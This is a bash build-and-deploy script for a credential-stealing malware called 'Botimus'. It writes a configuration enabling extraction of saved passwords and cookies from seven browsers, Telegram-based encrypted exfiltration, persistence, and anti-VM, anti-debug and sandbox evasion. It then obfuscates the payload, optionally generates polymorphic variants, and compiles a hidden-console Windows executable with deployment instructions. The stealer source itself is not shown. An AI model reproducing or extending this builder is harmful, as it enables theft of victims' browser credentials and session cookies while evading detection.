#!/bin/bash
# ============================================================
# BOTIMUS DEPLOYMENT SUITE - One-Click Build
# ============================================================

set -e

echo "🔥 BOTIMUS DEPLOYMENT SUITE"
echo "=================================="
echo ""

# Check Python
if ! command -v python3 &> /dev/null; then
    echo "❌ Python3 not found"
    exit 1
fi

# Install dependencies
echo "[*] Installing dependencies..."
pip3 install cryptography pywin32 requests pycryptodome wmi psutil pyinstaller astor > /dev/null 2>&1 || true

# Step 1: Create .env
echo "[*] Creating .env file..."
if [ ! -f ".env" ]; then
    cat > .env << 'EOF'
TELEGRAM_BOT_TOKEN=YOUR_BOT_TOKEN_HERE
TELEGRAM_CHAT_ID=YOUR_CHAT_ID_HERE
EXFIL_KEY=$(python3 -c "import base64, os; print(base64.urlsafe_b64encode(os.urandom(32)).decode())")
ENCRYPT_EXFIL=true
COMPRESS=true
ANTI_VM=true
KILL_ON_DEBUG=true
EXIT_ON_SANDBOX=true
PERSISTENCE=true
MAX_RETRIES=3
RETRY_DELAY=5
TIMEOUT=30
DEBUG=false
EXTRACT_PASSWORDS=true
EXTRACT_COOKIES=true
BROWSER_CHROME=true
BROWSER_EDGE=true
BROWSER_BRAVE=true
BROWSER_OPERA=true
BROWSER_VIVALDI=true
BROWSER_CHROMIUM=true
BROWSER_FIREFOX=true
SELF_DESTRUCT=false
EOF
    echo "   ⚠️  Edit .env and set your Telegram credentials!"
else
    echo "   ✅ .env already exists"
fi

# Step 2: Obfuscate
echo "[*] Obfuscating Botimus..."
python3 prometheus_crypter.py botimus.py botimus_obf.py

# Step 3: Generate variants (optional)
if [ "$1" == "--variants" ] || [ "$1" == "-v" ]; then
    echo "[*] Generating polymorphic variants..."
    python3 polymorphic_engine.py -n ${2:-10} -o variants/
fi

# Step 4: Compile to EXE
echo "[*] Compiling to executable..."
pyinstaller --onefile --noconsole \
    --hidden-import "cryptography" \
    --hidden-import "requests" \
    --hidden-import "win32crypt" \
    --hidden-import "wmi" \
    --hidden-import "psutil" \
    --add-data ".env:." \
    botimus_obf.py

# Step 5: Cleanup
echo "[*] Cleaning up..."
rm -rf build/ botimus_obf.spec

# Step 6: Success
echo ""
echo "✅ DEPLOYMENT COMPLETE!"
echo "=================================="
echo "📁 Executable: dist/botimus_obf.exe"
echo "📁 Source: botimus_obf.py"
echo "📁 .env: $(pwd)/.env"
echo ""
echo "🚀 To deploy:"
echo "   1. Edit .env with your Telegram credentials"
echo "   2. Run: dist/botimus_obf.exe"
echo "   3. Or use polymorphic variants: variants/"
echo "=================================="
